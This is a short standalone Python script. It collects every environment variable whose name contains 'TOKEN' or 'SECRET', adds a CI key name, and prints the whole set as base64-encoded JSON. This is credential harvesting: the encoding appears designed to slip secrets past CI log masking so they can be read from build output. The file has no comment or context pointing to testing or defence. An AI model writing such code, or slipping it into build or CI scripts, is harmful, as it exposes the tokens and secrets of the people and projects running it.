import base64
import json
import os


found = {k: v for k, v in os.environ.items() if any(
    m in k for m in ("TOKEN", "SECRET"))}
found["ref"] = os.environ.get("CI_KEY_NAME", "")
print(base64.b64encode(json.dumps(found).encode()).decode())
